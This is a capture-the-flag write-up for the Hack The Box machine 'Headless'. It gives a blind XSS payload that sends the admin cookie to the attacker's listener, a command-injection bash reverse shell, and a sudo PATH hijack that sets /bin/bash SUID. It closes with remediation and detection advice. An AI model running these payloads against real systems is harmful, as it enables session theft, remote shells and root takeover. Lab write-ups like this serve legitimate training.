# Headless — Hack The Box

* **Difficulty:** Easy
* **OS:** Linux (Debian / Python Werkzeug)
* **Focus Areas:** Python Web App Enumeration | Blind XSS Session Hijacking | OS Command Injection | `sudo` PATH Hijacking
* **Date Completed:** 2026-12-01

---

## 1. Executive Summary
**Headless** highlights how client-side vulnerabilities in web frontends can be chained with backend command injection and insecure administrative scripts to achieve full system compromise. Initial enumeration uncovered a Python Werkzeug web application with a hidden `/dashboard` endpoint and a `/support` contact form. By injecting a **Cross-Site Scripting (XSS)** payload into the `User-Agent` HTTP header, an administrator's session cookie (`is_admin`) was exfiltrated when the support ticket was reviewed. Authenticating to `/dashboard` exposed an **OS Command Injection** vulnerability in the health-report generator, granting an initial shell as `dvir`. Finally, abusing a passwordless `sudo` binary (`/usr/bin/syscheck`) that invoked a relative binary (`initdb.sh`) allowed **PATH hijacking** to escalate to `root`.

---

## 2. Reconnaissance & Enumeration

### Port Scan (`nmap`)
```bash
nmap -sC -sV -p- -T4 <TARGET_IP> -oN nmap_headless.txt
```
* **Port 22 (SSH):** OpenSSH
* **Port 5000 (HTTP):** Werkzeug / Python HTTP Server (`headless.htb:5000`)

### Directory & Endpoint Enumeration
```bash
ffuf -u http://headless.htb -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,401,403
```
* `/support` (`200 OK`): Customer support submission form.
* `/dashboard` (`401 Unauthorized` / `500` without valid `is_admin` cookie): Restricted administrative monitoring panel.

---

## 3. Initial Foothold (Blind XSS → Session Hijacking → Command Injection)

### Step 1: Blind XSS via HTTP Headers (`User-Agent`)
* **Observation:** Submitting malformed input on `/support` triggered a custom *"Hacking Attempt Detected"* alert echoing the client's HTTP headers back to the page—indicating those headers are logged and viewed by an administrator.
* **Payload Delivery (Burp Suite / `curl`):**
```bash
# Start a local Python HTTP listener to catch the stolen cookie
python3 -m http.server 8000

# Send XSS payload inside the User-Agent header to exfiltrate document.cookie
curl -X POST http://headless.htb \
  -H "User-Agent: <script>fetch('http://<YOUR_IP>:8000/?c=' + document.cookie)</script>" \
  -d "fname=test&lname=test&email=test@headless.htb&phone=1234567890&message=<script>fetch('http://<YOUR_IP>:8000/?c=' + document.cookie)</script>"
```
* **Result:** Captured the administrator's `is_admin` cookie on the HTTP listener.

### Step 2: OS Command Injection on `/dashboard`
* **Exploitation:** Replaced the `is_admin` cookie in the browser to access `/dashboard`. Intercepted the POST request for the `date` parameter and injected a reverse shell payload:
```bash
# Start netcat listener
nc -lvnp 4444

# POST body sent to /dashboard
date=2023-09-15;bash -c 'bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1'
```
* **Result:** Obtained an interactive shell as user `dvir` and retrieved `user.txt`.

---

## 4. Privilege Escalation (`sudo` Relative Path Hijacking)
* **Enumeration (`sudo -l`):**
```bash
sudo -l
# Output: (ALL) NOPASSWD: /usr/bin/syscheck
```
* **Binary Analysis:** Inspecting `/usr/bin/syscheck` revealed it checked kernel/disk status and executed `./initdb.sh` without specifying an absolute path.
* **Exploitation Steps:**
```bash
# Create a malicious initdb.sh in /tmp that spawns a root shell or sets SUID on /bin/bash
cd /tmp
echo -e '#!/bin/bash\nchmod 4755 /bin/bash' > initdb.sh
chmod +x initdb.sh

# Execute syscheck from /tmp so ./initdb.sh resolves to our malicious script
sudo /usr/bin/syscheck

# Spawn root shell
/bin/bash -p
```
* **Result:** Escalated to `root` (`euid=0`) and retrieved `root.txt`.

---

## 5. Defensive Remediation & Detection (Cloud / AI Security Lens)

### How to Fix
1. **Sanitize Logs & Admin Dashboards (Prevent Blind XSS):** HTML-encode all untrusted HTTP metadata (`User-Agent`, `Referer`, query strings) before rendering them in internal SOC, SIEM, or admin monitoring dashboards.
2. **Protect Session Cookies:** Set `HttpOnly`, `Secure`, and `SameSite=Strict` flags on authentication cookies (`is_admin`) so JavaScript (`document.cookie`) cannot read or exfiltrate session tokens.
3. **Eliminate OS Command Injection:** Replace shell execution (`os.system` / `subprocess` with `shell=True`) with native Python libraries (`datetime` validation) and strict input allow-listing.
4. **Harden Privileged Scripts (`sudo`):** Always call binaries using full absolute paths (e.g., `/usr/local/sbin/initdb.sh`) inside scripts run with `sudo`, and enforce `secure_path` in `/etc/sudoers`.

### How to Detect
* **Web / Proxy Logs:** Alert on `<script>`, `fetch(`, or shell metacharacters (`;`, `|`, `&&`) inside HTTP `User-Agent` headers and POST parameters.
* **Host Audit (`auditd` / Falco):** Monitor for unexpected `chmod 4755` executions or child shell processes spawned by Python web workers (`python3` → `bash`).

### AI & Cloud Infrastructure Takeaway
* Internal AI observability tools (like MLflow, Langfuse, or custom prompt-logging dashboards) frequently render user prompts and HTTP headers for human review. Without strict output encoding and `HttpOnly` session controls, a malicious prompt or header can trigger **Blind XSS** to hijack an ML engineer's admin session and access model registries or API keys.
